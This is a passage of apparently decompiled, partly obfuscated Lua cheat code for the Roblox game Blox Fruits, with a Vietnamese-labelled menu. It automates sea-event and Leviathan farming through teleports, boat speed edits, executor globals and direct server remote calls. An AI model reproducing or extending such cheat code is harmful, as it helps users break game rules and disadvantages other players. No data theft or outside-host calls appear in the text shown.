									or CheckTerrorShark() and _G.TerrorShark
									or CheckFishCrew() and _G.MobCrew
									or CheckPiranha() and _G.Piranha
									or CheckSeaBeast() and _G.SeaBeast1
									or CheckEnemiesBoat() and _G.FishBoat
									or _G.Leviathan1 and CheckFrozenDimension()
									or _G.HCM and CheckHauntedCrew()
									or _G.PGB and CheckPirateGrandBrigade()
									or plr.Character:WaitForChild("Humanoid").Sit == false

								plr.Character.Humanoid.Sit = false
							end
						else
							if v76 then
								return
							end

							if not _G.AutoResetLostBoat then
								TryBuySelectedBoat()
							elseif not World3 then
								TryBuySelectedBoat()
							elseif plr:GetAttribute("CurrentLocation") == "Tiki Outpost" then
								TryBuySelectedBoat()
							elseif
								plr.Data.LastSpawnPoint.Value ~= "Tiki"
								and plr.Data.LastSpawnPoint.Value ~= "Tiki2"
							then
								TryBuySelectedBoat()
							elseif plr:DistanceFromCharacter((Vector3.new(
								-8666855 / 512,
								9.086000442504883,
								433.864013671875
							))) > 1000 then
								plr.Character.Humanoid.Health = 0
							else
								TryBuySelectedBoat()
							end
						end
					end)
				end
			end)
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						for _, child in pairs(workspace.Boats:GetChildren()) do
							for _, part in pairs(workspace.Boats[child.Name]:GetDescendants()) do
								if part:IsA("BasePart") then
									part.CanCollide = not (_G.SailBoats or _G.Prehis_Find or _G.FindMirage or _G.AutofindKitIs or _G.SailBoat_Leviathan or _G.SailBoat_Hydra or _G.SailBoat_Tiki or _G.AutoFireShootHeartLeviathan)
								end
							end

							break
						end
					end)
				end
			end)
			Players:AddButton({
				Name = "Turn on increase Boats",
				Description = "Tăng tốc độ và hiệu suất thuyền",
				Callback = function()
					for _, descendant in pairs(workspace.Boats:GetDescendants()) do
						if not table.find(options2, descendant.Name) then
							continue
						end

						descendant.VehicleSeat.MaxSpeed = 440
						descendant.VehicleSeat.Torque = 0.2
						descendant.VehicleSeat.TurnSpeed = 5
						descendant.VehicleSeat.HeadsUpDisplay = true
					end
				end,
			})
			v2 = _G
			v2.SelectedSeaEvents = v2.SelectedSeaEvents or {}
			_G.IsAutoFarmingSeaEvent = false
			v3 = _G
			v3.DestroyIDKActive = false
			v3.DestroyIDKCombat = false
			local v342

			local function v343(isAutoFarmingSeaEvent)
				_G.Shark = false
				_G.Piranha = false
				_G.TerrorShark = false
				_G.MobCrew = false
				_G.HCM = false
				_G.PGB = false
				_G.FishBoat = false
				_G.SeaBeast1 = false

				if not (isAutoFarmingSeaEvent or _G.DestroyIDKActive) then
					return
				end

				for _, selectedSeaEvent in pairs(_G.SelectedSeaEvents) do
					local _g, v76

					if selectedSeaEvent == "Shark" then
						_g = _G
						v76 = "Shark"
					elseif selectedSeaEvent == "Piranha" then
						_g = _G
						v76 = "Piranha"
					elseif selectedSeaEvent == "Terror Shark" then
						_g = _G
						v76 = "TerrorShark"
					elseif selectedSeaEvent == "Fish Crew Member" then
						_g = _G
						v76 = "MobCrew"
					elseif selectedSeaEvent == "Haunted Crew Member" then
						_g = _G
						v76 = "HCM"
					elseif selectedSeaEvent == "Pirate Grand Brigade" then
						_g = _G
						v76 = "PGB"
					elseif selectedSeaEvent == "Fish Boat" then
						_g = _G
						v76 = "FishBoat"
					else
						if selectedSeaEvent ~= "Sea Beast" then
							continue
						end

						_g = _G
						v76 = "SeaBeast1"
					end

					_g[v76] = true
				end
			end

			Players:AddDropdown({
				Name = "Choose Sea Event",
				Description = "Chọn các mục tiêu muốn farm (có thể chọn nhiều)",
				Options = {
					"Shark",
					"Piranha",
					"Terror Shark",
					"Fish Crew Member",
					"Haunted Crew Member",
					"Pirate Grand Brigade",
					"Fish Boat",
					"Sea Beast",
				},
				Default = {},
				Flag = "selected_sea_events",
				MultiSelect = true,
				Callback = function(items)
					_G.SelectedSeaEvents = {}

					if type(items) == "table" then
						for k, item in pairs(items) do
							local insert, selectedSeaEvents

							if type(item) == "boolean" and item == true then
								insert = table.insert
								selectedSeaEvents = _G.SelectedSeaEvents
								item = k
							else
								if type(k) ~= "number" or type(item) ~= "string" then
									continue
								end

								insert = table.insert
								selectedSeaEvents = _G.SelectedSeaEvents
							end

							insert(selectedSeaEvents, item)
						end
					end

					if not _G.IsAutoFarmingSeaEvent and not _G.DestroyIDKActive then
						return
					end

					v343(_G.IsAutoFarmingSeaEvent)
				end,
			})
			Players:AddToggle({
				FarmFlags = { "AutoEscapeRoughSea" },
				Name = "Auto Escape Rough Sea",
				Description = "Tự động thoát khỏi Rough Sea",
				Default = false,
				Flag = "AutoEscapeRoughSea",
				Callback = function(autoEscapeRoughSea)
					_G.AutoEscapeRoughSea = autoEscapeRoughSea
				end,
			})
			local v344 = {}
			v344["Lv 1"] = Vector3.new(-21998, 30, -682)
			v344["Lv 2"] = Vector3.new(-26779, 30, -822)
			v344["Lv 3"] = Vector3.new(-31171, 30, -2256)
			v344["Lv 4"] = Vector3.new(-34054, 30, -2560)
			v344["Lv 5"] = Vector3.new(-38887, 30, -2162)
			local v77 = bit32.rshift(v69, 8)
			v344["Lv 6"] = Vector3.new(-44541, 30, -1244)

			local function v345(position)
				local v78 = 1e999
				local v79 = "Lv 1"

				for k, v80 in pairs(v344) do
					local magnitude = (position - v80).Magnitude

					if not (magnitude < v78) then
						continue
					end

					v79 = k
					v78 = magnitude
				end

				return v79
			end

			local v346 = 2500
			task.spawn(function()
				while task.wait(0.5) do
					if not _G.AutoEscapeRoughSea then
						continue
					end

					local v79 = _G.DangerSc == "Lv Infinite"

					if v79 then
						continue
					end

					local v346 = 2500
					pcall(function()
						local localPlayer = game.Players.LocalPlayer
						local locations = workspace:FindFirstChild("_WorldOrigin")
							and workspace._WorldOrigin:FindFirstChild("Locations")
						local roughSea = locations and locations:FindFirstChild("Rough Sea")

						if not roughSea then
							return
						end

						if not roughSea:IsA("BasePart") then
							return
						end

						local distanceFromCharacter = localPlayer:DistanceFromCharacter(roughSea.Position)

						if not (distanceFromCharacter > 0) then
							return
						end

						if not (distanceFromCharacter <= v346) then
							return
						end

						local character = localPlayer.Character
						local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")

						if not humanoidRootPart then
							return
						end

						local v80 = v345(humanoidRootPart.Position)
						local dangerSc

						if v80 == "Lv 1" then
							dangerSc = "Lv 2"
						elseif v80 == "Lv 2" then
							dangerSc = "Lv 3"
						elseif v80 == "Lv 3" then
							dangerSc = "Lv 4"
						elseif v80 == "Lv 4" then
							dangerSc = "Lv 5"
						elseif v80 == "Lv 5" then
							dangerSc = "Lv 6"
						elseif v80 == "Lv 6" then
							dangerSc = "Lv 5"
						else
							dangerSc = v80
						end

						if
							_G.DangerSc
							and v344[_G.DangerSc]
							and (humanoidRootPart.Position - v344[_G.DangerSc]).Magnitude > 500
						then
							dangerSc = _G.DangerSc
						end

						if _G.DangerSc == dangerSc then
							return
						end

						_G.DangerSc = dangerSc
						v32:Notify({
							Title = "Đang thoát khỏi Rough Sea",
							Content = "Vị trí: " .. v80 .. " Đang đến " .. dangerSc,
							Duration = 5,
						})
					end)
				end
			end)
			Players:AddToggle({
				Name = "Farm M1 Fruit Only",
				Description = "Chuyển Sang Trái Và Dùng M1 (chỉ áp dụng cho: Sea Beast, Leviathan, Fish Boat, Pirate Grand Brigade)",
				Default = false,
				Flag = "farm_m1_fruit_sea",
				Callback = function(farmM1FruitSea)
					_G.FarmM1FruitSea = farmM1FruitSea
				end,
			})
			Players:AddToggle({
				Name = "Farm Use Gun Only",
				Description = "Chuyển Sang Súng Dùng M1 Và Chiêu",
				Default = false,
				Flag = "farm_m1_gun_sea",
				Callback = function(farmM1Gun)
					_G.FarmM1Gun = farmM1Gun
				end,
			})
			local v347 = Players:AddDropdown({
				Name = "Select Friend Sea Event",
				Options = v276(),
				Multi = false,
				Default = nil,
				Flag = "sea_event_friend",
				Callback = function(seaEventFriend)
					_G.SeaEventFriend = seaEventFriend
				end,
			})
			Players:AddButton({
				Name = "Refresh Sea Event Friends",
				Callback = function()
					if not v347.Refresh then
						return
					end

					v347:Refresh(v276())
				end,
			})
			Players:AddToggle({
				Name = "Sea Event With Friend",
				Description = "Săn Sea Event Multi",
				Default = false,
				Flag = "auto_sea_event_friend",
				Callback = function(autoSeaEventWithFriend)
					_G.AutoSeaEventWithFriend = autoSeaEventWithFriend
				end,
			})
			Players:AddToggle({
				FarmFlags = { "IsAutoFarmingSeaEvent" },
				Name = "Auto Farm Sea Event",
				Description = "Tự động farm các mục tiêu đã chọn",
				Default = false,
				Flag = "auto_farm_sea_event",
				Callback = function(isAutoFarmingSeaEvent)
					_G.IsAutoFarmingSeaEvent = isAutoFarmingSeaEvent
					v343(isAutoFarmingSeaEvent)
				end,
			})
			task.spawn(function()
				while task.wait(0.5) do
					pcall(function()
						local destroyIDKActive, flag

						if
							_G.AutoDestroyIDK
							and _G.SailBoat_Leviathan
							and World3
							and not (CheckFrozenDimension() or workspace.Map:FindFirstChild("LeviathanGate") or v141())
						then
							destroyIDKActive = v342 == "-1"
							flag = true
						else
							flag = false
							destroyIDKActive = false
						end

						if destroyIDKActive ~= _G.DestroyIDKActive then
							_G.DestroyIDKActive = destroyIDKActive
							v343(_G.IsAutoFarmingSeaEvent)
						end

						local v81 = _G.Shark and CheckShark()
							or _G.Piranha and CheckPiranha()
							or _G.TerrorShark and CheckTerrorShark()
							or _G.MobCrew and CheckFishCrew()
							or _G.HCM and CheckHauntedCrew()
							or _G.PGB and CheckPirateGrandBrigade(_G.DestroyIDKActive and 2500 or nil)
							or _G.FishBoat and CheckEnemiesBoat()
							or _G.SeaBeast1 and CheckSeaBeast()
						local _g = _G
						_g.DestroyIDKCombat = if flag then v81 and true or false else false
						local ply = ply
						local firstChild = ply.FindFirstChild(ply, _G.SeaEventFriend or "")
						local humanoidRootPart = firstChild
							and firstChild.Character
							and firstChild.Character:FindFirstChild("HumanoidRootPart")
						local v83 = v15()

						if not _G.AutoSeaEventWithFriend then
							return
						end

						if _G.IsAutoFarmingSeaEvent and not v81 then
							if not (v83 and humanoidRootPart) then
								return
							end

							if not ((v83.Position - humanoidRootPart.Position).Magnitude > 10) then
								return
							end

							_tp(humanoidRootPart.CFrame)
						end
					end)
				end
			end)
			local v348 = bit32.bxor(v56, 844820292)

			local function v349(p)
				UseGlobalSkills(p)

				if v348 ~= 533873301 then
					return
				end

				local v81 = v348
				v348 = bit32.bxor(v81, 1771967089)
			end

			local function v350()
				local humanoid = plr.Character and plr.Character:FindFirstChildOfClass("Humanoid")

				if not humanoid then
					return
				end

				if not humanoid.Sit then
					return
				end

				humanoid.Sit = false
				humanoid.Jump = true
			end

			local function v351(name, key, callback, kill)
				if not _G[key] then
					return
				end

				if not callback() then
					return
				end

				for _, child in pairs(workspace.Enemies:GetChildren()) do
					if not (child.Name == name and v6.Alive(child) and child:FindFirstChild("HumanoidRootPart")) then
						continue
					end

					local v81 = v15()

					if not (v81 and (child.HumanoidRootPart.Position - v81.Position).Magnitude <= 1200) then
						continue
					end

					local character = plr.Character

					repeat
						v350()
						task.wait()
						local v82 = v15()
						local humanoid = character and character:FindFirstChildOfClass("Humanoid")

						if plr.Character ~= character or not humanoid or humanoid.Health <= 0 or not v82 then
							break
						end

						kill(child, _G[key])
						local v83 = _G[key]
						local v84 = if v83 then not child.Parent else not v83
					until v84 or child.Humanoid.Health <= 0 or plr.Character ~= character
				end
			end

			v3 = task.spawn
			v2 = bit32.bxor(v56, 872944421)
			callback2 = v348
			v348 = bit32.bxor(callback2, v2)
			v3(function()
				while task.wait(Sec) do
					pcall(function()
						if not v15() then
							return
						end

						if _G.Shark then
							local checkShark = CheckShark
							v351("Shark", "Shark", checkShark, v6.Kill)
						end

						if _G.Piranha then
							local checkPiranha = CheckPiranha
							v351("Piranha", "Piranha", checkPiranha, v6.Kill)
						end

						if _G.MobCrew then
							local checkFishCrew = CheckFishCrew
							v351("Fish Crew Member", "MobCrew", checkFishCrew, v6.Kill)
						end

						if _G.HCM then
							local checkHauntedCrew = CheckHauntedCrew
							v351("Haunted Crew Member", "HCM", checkHauntedCrew, v6.Kill)
						end

						if _G.TerrorShark and CheckTerrorShark() then
							for _, child in pairs(workspace.Enemies:GetChildren()) do
								if not (child.Name == "Terrorshark" and v6.Alive(child) and child:FindFirstChild("HumanoidRootPart")) then
									continue
								end

								local v82 = v15()

								if not (v82 and (child.HumanoidRootPart.Position - v82.Position).Magnitude <= 1600) then
									continue
								end

								repeat
									v350()
									task.wait()
									local v83, v84

									if _G.FarmM1Gun then
										weaponSc("Gun")
										_tp(child.HumanoidRootPart.CFrame * CFrame.new(0, 250, 0))
										AitSeaSkill_Custom = child.HumanoidRootPart.CFrame
										local getgenv = getgenv()
										getgenv.Mousepos = CFrame.new(AitSeaSkill_Custom.Position)
										v83 = v349
										v84 = "Gun"
										v83(v84)
									elseif _G.FarmM1FruitSea then
										weaponSc("Blox Fruit")
										v83 = _tp
										v84 = child.HumanoidRootPart.CFrame * CFrame.new(0, 15, 0)
										v83(v84)
									else
										v6.KillSea(child, _G.TerrorShark)
									end

									local terrorShark = _G.TerrorShark
									local v85 = if terrorShark then not child.Parent else not terrorShark
								until v85 or child.Humanoid.Health <= 0

								if _G.DragoV3 and child.Humanoid.Health <= 0 then
									DracoV3ReadyToTurnIn = true
								end
							end
						end

						if _G.SeaBeast1 and CheckSeaBeast() then
							for _, child in pairs(workspace.SeaBeasts:GetChildren()) do
								if not (child:FindFirstChild("HumanoidRootPart") and child:FindFirstChild("Health") and child.Health.Value > 0) then
									continue
								end

								local v82 = v15()

								if not (v82 and (child.HumanoidRootPart.Position - v82.Position).Magnitude <= 1200) then
									continue
								end

								local v83 = 0
								local v84 = false

								repeat
									v350()
									task.wait()
									local now = tick()

									if _G.FarmM1FruitSea or _G.FarmM1Gun then
										if now - v83 >= 0.5 then
											local humanoidRootPart = child.HumanoidRootPart
											local position = humanoidRootPart.Position
											_tp(math.abs(position.Y + 60) <= 175 and humanoidRootPart.CFrame * CFrame.new(0, 200, _G.FarmM1FruitSea and 0 or 75) or CFrame.new(position.X, 140, position.Z))
											v83 = now
										end

										weaponSc(_G.FarmM1FruitSea and "Blox Fruit" or "Gun")

										if
											_G.FarmM1Gun
											and plr:DistanceFromCharacter(child.HumanoidRootPart.Position) < 400
										then
											AitSeaSkill_Custom = CFrame.new(
												child.HumanoidRootPart.Position.X,
												40,
												child.HumanoidRootPart.Position.Z
											)
											local getgenv = getgenv()
											getgenv.Mousepos = CFrame.new(AitSeaSkill_Custom.Position)
											v349("Gun")
										end
									else
										if now - v83 >= 0.3 then
											local humanoidRootPart = child.HumanoidRootPart
											local position = humanoidRootPart.Position
											_tp(math.abs(position.Y + 60) <= 175 and humanoidRootPart.CFrame * CFrame.new(0, 200, 75) or CFrame.new(position.X, 140, position.Z))
											v83 = now
										end

										if
											plr:DistanceFromCharacter(child.HumanoidRootPart.Position) < 400
											and not v84
										then
											AitSeaSkill_Custom = CFrame.new(
												child.HumanoidRootPart.Position.X,
												40,
												child.HumanoidRootPart.Position.Z
											)
											local getgenv = getgenv()
											getgenv.Mousepos = CFrame.new(AitSeaSkill_Custom.Position)
											v84 = true
											task.spawn(function()
												v349()
												v84 = false
											end)
										end
									end

									local seaBeast1 = _G.SeaBeast1
									local v85

									if seaBeast1 then
										v85 = not child:FindFirstChild("HumanoidRootPart")
									else
										v85 = not seaBeast1
									end
								until v85 or not child.Parent or child.Health.Value <= 0
							end
						end

						if _G.FishBoat and CheckEnemiesBoat() then
							for _, child in pairs(workspace.Enemies:GetChildren()) do
								if not (child.Name == "FishBoat" and child:FindFirstChild("Health") and child.Health.Value > 0 and child:FindFirstChild("Engine")) then
									continue
								end

								local v82 = v15()

								if not (v82 and (child.Engine.Position - v82.Position).Magnitude <= 1200) then
									continue
								end

								local v83 = 0

								repeat
									v350()
									task.wait()
									local now = tick()

									if _G.FarmM1FruitSea or _G.FarmM1Gun then
										if now - v83 >= 0.5 then
											_tp(child.Engine.CFrame * CFrame.new(0, _G.FarmM1FruitSea and -30 or 150, -15))
											v83 = now
										end

										weaponSc(_G.FarmM1FruitSea and "Blox Fruit" or "Gun")

										if _G.FarmM1Gun then
											AitSeaSkill_Custom = child.Engine.CFrame
											local getgenv = getgenv()
											getgenv.Mousepos = CFrame.new(AitSeaSkill_Custom.Position)
											v349("Gun")
										end
									else
										if now - v83 >= 0.3 then
											_tp(child.Engine.CFrame * CFrame.new(0, 150, -25))
											v83 = now
										end

										if plr:DistanceFromCharacter(child.Engine.CFrame.Position) <= 170 then
											AitSeaSkill_Custom = child.Engine.CFrame
											local getgenv = getgenv()
											getgenv.Mousepos = CFrame.new(AitSeaSkill_Custom.Position)
											v349()
										end
									end

									local fishBoat = _G.FishBoat
									local v84 = if fishBoat then not child.Parent else not fishBoat
								until v84 or not child:FindFirstChild("Engine") or child.Health.Value <= 0
							end
						end

						if not _G.PGB then
							return
						end

						if not CheckPirateGrandBrigade(2500) then
							return
						end

						for _, name in ipairs({ "PirateBrigade", "PirateGrandBrigade" }) do
							for _, child in ipairs(workspace.Enemies:GetChildren()) do
								if not _G.PGB then
									break
								end

								if not (child.Name == name and child.Parent and child:FindFirstChild("Health") and child.Health.Value > 0) then
									continue
								end

								if not child:FindFirstChild("Engine") then
									continue
								end

								local v84 = v15()

								if not (v84 and (child.Engine.Position - v84.Position).Magnitude <= 2500) then
									continue
								end

								local v85 = 0

								repeat
									v350()
									task.wait()
									local now = tick()

									if
										name == "PirateGrandBrigade"
										and now - v85 >= 0.3
										and CheckPirateGrandBrigade(2500, "PirateBrigade")
									then
										break
									end

									if _G.FarmM1Gun then
										if now - v85 >= 0.5 then
											_tp(_G.FarmM1Gun and child.Engine.CFrame * CFrame.new(0, 150, 0) or child.Engine.CFrame)
											v85 = now
										end

										weaponSc("Gun")
										AitSeaSkill_Custom = child.Engine.CFrame
										local getgenv = getgenv()
										getgenv.Mousepos = CFrame.new(AitSeaSkill_Custom.Position)
										v349("Gun")
									else
										if now - v85 >= 0.3 then
											if child.Name == "PirateBrigade" then
												_tp(child.Engine.CFrame * CFrame.new(0, 150, -10))
											elseif child.Name == "PirateGrandBrigade" then
												_tp(child.Engine.CFrame * CFrame.new(0, 150, -15))
											end

											v85 = now
										end

										if plr:DistanceFromCharacter(child.Engine.CFrame.Position) <= 170 then
											AitSeaSkill_Custom = child.Engine.CFrame
											local getgenv = getgenv()
											getgenv.Mousepos = CFrame.new(AitSeaSkill_Custom.Position)
											v349()
										end
									end

									local pgb = _G.PGB
									local v86 = if pgb then not child.Parent else not pgb
								until v86 or not child:FindFirstChild("Engine") or child.Health.Value <= 0
							end
						end
					end)
				end
			end)

			if World3 then
				Players:AddSection("Leviathan Event")
				Players:AddDropdown({
					Name = "Select Enchant Scroll",
					Description = "Chọn cuộn muốn chế",
					Options = { "CommonScroll", "RareScroll", "LegendaryScroll", "MythicalScroll" },
					Default = "CommonScroll",
					Flag = "EnchantScrollType",
					Callback = function(selectedEnchantScroll)
						_G.SelectedEnchantScroll = selectedEnchantScroll
					end,
				})
				Players:AddToggle({
					Name = "Auto Craft Enchant Scroll",
					Description = "Tự chế cuộn đã chọn; chế cuộn cấp trước nếu cần mở khóa",
					Default = false,
					Flag = "AutoCraftEnchantScroll",
					Callback = function(autoCraftEnchantScroll)
						_G.AutoCraftEnchantScroll = autoCraftEnchantScroll
					end,
				})
				task.spawn(function()
					while task.wait(5) do
						if _G.AutoCraftEnchantScroll then
							pcall(function()
								local rfCraft = replicated.Modules.Net["RF/Craft"]
								local v82 = _G.SelectedEnchantScroll or "CommonScroll"
								local total = 1
								local v83 = 4
								local v84 = 1

								while true do
									local v85 = rfCraft:InvokeServer("Check", v82)

									if type(v85) ~= "table" then
										break
									end

									if type(v85.Result) ~= "table" then
										return
									end

									if v85.Result.Could then
										rfCraft:InvokeServer("Craft", v82, 1, {})
										break
									end

									local match = tostring(v85.Result.ErrorMessage):match("more (%a+) Scrolls? to unlock")

									if not match then
										return
									end

									if not table.find({ "Common", "Rare", "Legendary" }, match) then
										return
									end

									v82 = match .. "Scroll"
									total += v84

									if not (total <= v83) then
										return
									end
								end
							end)
						end
					end
				end)
				local v352 = Players:AddParagraph("Spy Status", "")
				task.spawn(function()
					while task.wait(3) do
						pcall(function()
							local v83 = replicated.Remotes.CommF_:InvokeServer("InfoLeviathan", "1")
							local v84 = string.match(tostring(v83), "%-?%d+")

							if not v84 then
								return
							end

							if v342 == "-1" and table.find({ "1", "2", "3", "4", "5" }, v84) and _G.WebhookSpyReady then
								task.spawn(thread2, "🧭 Spy đã hết cooldown. Có thể tiếp tục hối lộ và săn Leviathan.")
							end

							v342 = v84

							if v84 == "5" then
								v352:SetDesc("Leviathan : The Leviathan is out there!")
							elseif v84 == "-1" then
								v352:SetDesc("Leviathan : I don't know ")
							else
								if v84 ~= "1" and v84 ~= "2" and v84 ~= "3" and v84 ~= "4" then
									return
								end

								v352:SetDesc("Leviathan : Can Spy")
							end
						end)
					end
				end)
				Players:AddButton({
					Name = "Buy Fragments with Spy",
					Description = "Hối lộ Thằng lol Npc",
					Callback = function()
						local v83 = replicated.Remotes.CommF_:InvokeServer("InfoLeviathan", "1")

						if string.match(tostring(v83), "%d+") ~= "5" then
							replicated.Remotes.CommF_:InvokeServer("InfoLeviathan", "2")
						end
					end,
				})
				v3 = v56 - 1006808
				local v353 = Players:AddParagraph("FrozenDimension Status", "")
				task.spawn(function()
					pcall(function()
						while task.wait(0.2) do
							local setDesc, v85, v86

							if workspace._WorldOrigin.Locations:FindFirstChild("Frozen Dimension") then
								setDesc = v353.SetDesc
								v85 = v353
								v86 = "Frozen Dimension : True"
							else
								setDesc = v353.SetDesc
								v85 = v353
								v86 = "Frozen Dimension : False"
							end

							setDesc(v85, v86)
						end
					end)
				end)
				Players:AddToggle({
					FarmFlags = { "SailBoat_Leviathan" },
					Name = "Auto Find Leviathan",
					Description = "Tự động tìm Leviathan",
					Default = false,
					Flag = "AutoFindLeviathan",
					Callback = function(sailBoat_Leviathan)
						_G.SailBoat_Leviathan = sailBoat_Leviathan
					end,
				})
				Players:AddToggle({
					FarmFlags = { "AutoDestroyIDK" },
					Name = "Auto Destroy IDK",
					Description = "Đánh sự kiện biển đã chọn khi tìm Leviathan và Spy báo I don't know.",
					Default = false,
					Flag = "AutoDestroyIDK",
					Callback = function(autoDestroyIDK)
						_G.AutoDestroyIDK = autoDestroyIDK

						if autoDestroyIDK then
							return
						else
							local _g = _G
							_g.DestroyIDKActive = false
							_g.DestroyIDKCombat = false
							v343(_G.IsAutoFarmingSeaEvent)
						end
					end,
				})
				callback3 = {
					Name = "Select Leviathan Boat Owner",
					Description = "Chọn người sở hữu thuyền có Cannon",
					Options = v286(),
					Flag = "LeviathanCannonOwner",
				}
				local v354 = bit32.bxor(v69, 609389129)

				v2 = function(leviathanCannonOwner)
					_G.LeviathanCannonOwner = leviathanCannonOwner

					if v354 + 341215059 ~= 14769636 then
						return
					end

					local v87 = v354
					v354 = bit32.bxor(v87, 3977809845)
				end

				callback2 = bit32.bxor(v3, 726317183)
				v179 = v354
				v354 = bit32.bxor(v179, callback2)
				callback3.Callback = v2
				local v355 = Players:AddDropdown(callback3)
				Players:AddButton({
					Name = "Refresh Leviathan Players",
					Callback = function()
						v355:Refresh(v286())
					end,
				})
				Players:AddToggle({
					FarmFlags = { "LeviathanMultiCannon" },
					Name = "Auto Join Cannon Leviathan",
					Description = "Tự vào Cannon trống trên thuyền của người đã chọn",
					Default = false,
					Flag = "LeviathanMultiCannon",
					Callback = function(leviathanMultiCannon)
						_G.LeviathanMultiCannon = leviathanMultiCannon
					end,
				})
				task.spawn(function()
					while task.wait(0.5) do
						pcall(function()
							if not _G.LeviathanMultiCannon then
								return
							end

							if v141() then
								return
							end

							if _G.Leviathan1 then
								for _, child in ipairs(workspace.SeaBeasts:GetChildren()) do
									local health = child:FindFirstChild("Health")

									if
										child.Name ~= "Leviathan"
										and child.Name ~= "Leviathan Segment"
										and child.Name ~= "Leviathan Tail"
										or not health
									then
										continue
									end

									if health.Value > 0 then
										return
									end
								end
							end

							local character = plr.Character
							local humanoid = character and character:FindFirstChildOfClass("Humanoid")

							if not humanoid then
								return
							end

							local seatPart = humanoid.SeatPart

							if not (seatPart and seatPart.Parent) or seatPart.Parent.Name ~= "Cannon" then
								for _, folder in ipairs(workspace.Boats:GetChildren()) do
									local owner = folder:FindFirstChild("Owner")

									if not (owner and tostring(owner.Value) == _G.LeviathanCannonOwner) then
										continue
									end

									for _, descendant in ipairs(folder:GetDescendants()) do
										local seat = descendant.Name == "Cannon" and descendant:FindFirstChild("Seat")

										if seat and not seat:FindFirstChild("SeatWeld") then
											_tp(seat.CFrame * CFrame.new(0, 1, 0), "seat")
											return
										end
									end
								end
							end
						end)
					end
				end)
				task.spawn(function()
					while task.wait(Sec) do
						if not _G.SailBoat_Leviathan or v141() then
							continue
						end

						pcall(function()
							if workspace.Map:FindFirstChild("LeviathanGate") then
								if not plr.Character then
									_G.SailBoat_Leviathan = false
									return
								end

								if plr.Character:FindFirstChild("Humanoid") then
									plr.Character.Humanoid.Sit = false
								end

								_G.SailBoat_Leviathan = false
							else
								if _G.DestroyIDKCombat then
									return
								end

								local v90 = CheckBoat()

								if not v90 then
									TryBuySelectedBoat(0.5)
								elseif plr.Character.Humanoid.Sit == false then
									local v91 = v90.VehicleSeat.CFrame * CFrame.new(0, 1, 0)
									_tp(v91, "seat")
								else
									while true do
										task.wait()

										if v141() or _G.DestroyIDKCombat then
											break
										end

										if workspace.Map:FindFirstChild("LeviathanGate") then
											plr.Character.Humanoid.Sit = false
											_G.SailBoat_Leviathan = false
											break
										else
											local v91 = CheckEnemiesBoat()
												or CheckPirateGrandBrigade()
												or CheckTerrorShark()
												or v21()
												or CheckShark()
											_tp(
												CFrame.new(-10000000, GetStableBoatHeight(40, 500, v91, 6), 37016.25),
												"boat"
											)

											if
												not _G.SailBoat_Leviathan
												or plr.Character:WaitForChild("Humanoid").Sit == false
											then
												break
											end
										end
									end

									plr.Character.Humanoid.Sit = false
								end
							end
						end)
					end
				end)
				Players:AddToggle({
					FarmFlags = { "FrozenTP" },
					Name = "Auto Teleport Frozen Dimension",
					Description = "Bay đến Frozen Và tự động triệu hồi",
					Default = false,
					Flag = "AutoTeleportFrozenDimension",
					Callback = function(frozenTP)
						_G.FrozenTP = frozenTP
					end,
				})
				task.spawn(function()
					while task.wait(Sec) do
						if _G.FrozenTP then
							pcall(function()
								local frozenWatcher = workspace._WorldOrigin.Locations:FindFirstChild("Frozen Dimension")
									and workspace:FindFirstChild("Frozen Watcher", true)
								local humanoidRootPart = frozenWatcher
									and frozenWatcher:FindFirstChild("HumanoidRootPart")

								if not humanoidRootPart then
									return
								end

								local humanoidRootPart2 = plr.Character
									and plr.Character:FindFirstChild("HumanoidRootPart")

								if not humanoidRootPart2 then
									_tp(humanoidRootPart.CFrame)
								elseif (humanoidRootPart2.Position - humanoidRootPart.Position).Magnitude <= 8 then
									replicated.Remotes.CommF_:InvokeServer("OpenLeviathanGate")
								else
									_tp(humanoidRootPart.CFrame)
								end
							end)
						end
					end
				end)
				Players:AddToggle({
					FarmFlags = { "Leviathan1" },
					Name = "Auto Farm Leviathan",
					Description = "Tự động farm Leviathan",
					Default = false,
					Flag = "auto_farm_leviathan",
					Callback = function(leviathan)
						_G.Leviathan1 = leviathan
					end,
				})
				v2 = (bit32.band)(4304871958, 4294967295)
				Players:AddSlider({
					Name = "Damage Before Switch Segment",
					Min = 0,
					Max = 100000,
					Default = 60000,
					Flag = "ValueDamageMultiSegments",
					Callback = function(valueDamageMultiSegments)
						_G.ValueDamageMultiSegments = valueDamageMultiSegments
					end,
				})
				Players:AddToggle({
					Name = "Rotate Leviathan Segments",
					Description = "Đổi segment khi damage đã đạt ngưỡng đã chọn",
					Default = false,
					Flag = "AttackMultiSegmentsLeviathan",
					Callback = function(attackMultiSegmentsLeviathan)
						_G.AttackMultiSegmentsLeviathan = attackMultiSegmentsLeviathan
					end,
				})
				local v356
				local v357
				local v358 = 530995341

				local function v359()
					local playerGui = plr.PlayerGui

					if v358 + 457822992 == 404718657 then
						local v93 = v358
						v358 = bit32.bxor(v93, 1760060359)
					end

					local dmgCounter = playerGui.Main:FindFirstChild("DmgCounter")

					if not dmgCounter then
						v356 = nil
						return
					end

					if not dmgCounter.Visible then
						v356 = nil
						return
					end

					local text = dmgCounter:FindFirstChild("Text")
					local text2 = text and tonumber(text.Text)

					if not text2 then
						return
					end

					local v93 = v356
					v356 = text2

					if not v93 then
						return text2
					end

					if not (text2 < v93) then
						return text2 - v93
					end

					return text2
				end

				callback2 = task.spawn
				callback3 = bit32.bxor(v3, 1041610756)
				v179 = v358
				v358 = bit32.bxor(v179, callback3)
				callback2(function()
					while task.wait(Sec) do
						pcall(function()
							if not _G.Leviathan1 then
								return
							end

							local valueDamageMultiSegments = _G.ValueDamageMultiSegments

							local function fn()
								local seaBeasts = workspace.SeaBeasts

								local function fn2(child)
									local humanoidRootPart = child:FindFirstChild("HumanoidRootPart")

									if not humanoidRootPart then
										return humanoidRootPart
									end

									local health = child:FindFirstChild("Health")

									if not health then
										return health
									end

									local selected = child.Health.Value > 0

									if not selected then
										return selected
									end

									local attackMultiSegmentsLeviathan = _G.AttackMultiSegmentsLeviathan
									local v96 = not attackMultiSegmentsLeviathan

									if not attackMultiSegmentsLeviathan then
										return v96
									end

									local tinhdamage = child:FindFirstChild("Tinhdamage")
									local v97 = not tinhdamage

									if not tinhdamage then
										return v97
									end

									return child.Tinhdamage.Value < valueDamageMultiSegments
								end

								if _G.AttackMultiSegmentsLeviathan then
									local v95 = 2
									local v96 = 1
									local total = 1
									local v97, v98, v99 = ipairs({ 2, 3, 4 })
									local v100

									if type(v97) == "function" then
